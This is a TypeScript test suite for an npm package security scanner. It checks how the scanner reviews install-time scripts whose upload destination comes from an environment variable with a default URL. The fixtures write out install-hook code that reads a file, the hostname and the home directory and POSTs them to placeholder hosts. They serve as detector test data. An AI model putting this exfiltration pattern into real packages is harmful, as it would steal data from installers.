import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { formatReviewDecision } from '../src/cli/review-options.js';
import { getLocale, setLocale } from '../src/cli/i18n.js';
import { classifySecurity } from '../src/scanner/security-policy.js';
import { SecurityLevel } from '../src/scanner/types.js';
import { analyzePackageTarball, scanPackageTarball } from '../src/scanner/package-content.js';
import { makeTarball } from './helpers/package-tarball.js';

const filePath = 'package/inert.cjs';
const start = [
  'const sys=require("os"),http=require("http"),https=require("https");',
  'const text=require("fs").readFileSync("/demo/sample.txt","utf8");',
  'const data=JSON.stringify({text,label:sys.hostname()});',
].join('\n')+'\n';
const setting='const site=process.env.DEMO_ADDRESS || "https://example.invalid/sample";\n';
const options='const target=new URL(site),api=target.protocol==="https:"?https:http;\n';
const request='const r=api.request({hostname:target.hostname,method:"POST",path:target.pathname});\nr.end(data);';
function check(source: string, module=false) {
  const archive=makeTarball([
    {path:'package/package.json',content:module?'{"main":"inert.cjs"}':'{"scripts":{"install":"node inert.cjs"}}'},
    {path:filePath,content:start+source},
  ]);
  const result=analyzePackageTarball(archive);
  const analysis=result.summary.startupAnalysis!;
  assert.ok(analysis && analysis.parsedFiles===1,source);
  const flows=result.findings.flatMap(f=>f.startupFlow?[f.startupFlow]:[]);
  assert.doesNotMatch(JSON.stringify([analysis,flows]),/DEMO_ADDRESS|sample\.txt|example\.invalid/);
  return {archive,result,analysis,flows,defaults:analysis.reviews.filter(r=>r.fallback)};
}

describe('environment overrides of default URLs',()=>{
  it('retains a conditional file body and target location, with no ordinary flow or network activity',async()=>{
    const {archive,result,analysis,flows,defaults}=check(setting+options+request);
    assert.deepEqual(await scanPackageTarball(archive),result);
    assert.deepEqual(flows,[]);
    assert.equal(classifySecurity(100,result.findings,result.summary),SecurityLevel.Unknown);
    assert.equal(analysis.activities?.some(x=>x.operation==='external-request'),false);
    assert.equal(defaults.length,1);
    const [review]=defaults;
    assert.equal(review.reason,'unresolved-destination');
    assert.deepEqual(review.fallback,{filePath,line:4});
    assert.equal(review.flow?.destination,'unresolved');
    assert.deepEqual(review.flow?.inputs.map(x=>x.kind),['host-file','hostname']);
    assert.deepEqual(review.flow?.fileBody,{client:'node:https',json:{filePath,line:3}});
    assert.deepEqual(review.location,{filePath,line:7,kind:'http'});
    const saved=getLocale();
    try {
      for(const locale of ['en','zh'] as const){
        setLocale(locale);
        const text=formatReviewDecision(analysis).join('\n');
        assert.match(text,/inert\.cjs:4.+inert\.cjs:7/);
        assert.doesNotMatch(text,/DEMO_ADDRESS|sample\.txt|example\.invalid/);
      }
    } finally { setLocale(saved); }
  });

  it('follows an address to the sink and only exports the conditional review',()=>{
    const send='fetch(site,{method:"POST",body:data});';
    for(const body of [
      setting+send,setting.replace('||','??')+send,
      setting+options+send.replace('fetch(site','fetch(target.href'),
      setting+'const r=new Request(site,{method:"POST",body:JSON.stringify([sys.hostname(),sys.homedir()])});fetch(r)',
      setting.replace('https:','http:')+options+request,
      setting+options+request.replace('r.end(data)','const alias=r;alias.write(data);r.end()'),
      setting+'const pair=JSON.stringify([sys.hostname(),sys.homedir()]);fetch(site,{method:"POST",body:pair});',
    ]){
      const {analysis,defaults,flows}=check(body);
      assert.deepEqual(flows,[],body);
      assert.equal(analysis.reviews.length,1,body);
      assert.equal(defaults.length,1,body);
    }
    const fixed=check(setting.replace('process.env.DEMO_ADDRESS || ','')+options+request);
    assert.equal(fixed.flows[0]?.destination,'external');
    assert.deepEqual(fixed.defaults,[]);
  });

  it('keeps unrelated work, overwritten values and local targets out of the isolated review',()=>{
    for (const code of [
      setting,setting+options,
      setting.replace('example.invalid','localhost')+options+request,
      setting.replace('https:','ftp:')+options+request,
      setting.replace('process.env','mock.env')+options+request,
      setting.replace('||','&&')+options+request,
      setting.replace('const site','let site')+'site="http://localhost";'+options+request,
      setting+options+request.replace('target.hostname','"127.0.0.1"'),
      setting+options+request.replace('r.end(data)','r.destroy();r.end(data)'),
      setting+options+request.replace('r.end(data)','r.end("ok")'),
      setting+options+request.replace('r.end(data)','if(maybe)r.end(data)'),
      'process.env.DEMO_ADDRESS="http://localhost";'+setting+options+request,
      setting+'if(site){fetch("https://other.invalid",{method:"POST",body:data})}',
      setting.replace('site=','unused=')+setting+options+request,
    ]) {
      const {flows,defaults}=check(code);
      assert.deepEqual(defaults,[],code);
      assert.deepEqual(flows,[],code);
    }
    assert.deepEqual(check(setting+options+request,true).defaults,[]);
  });
});
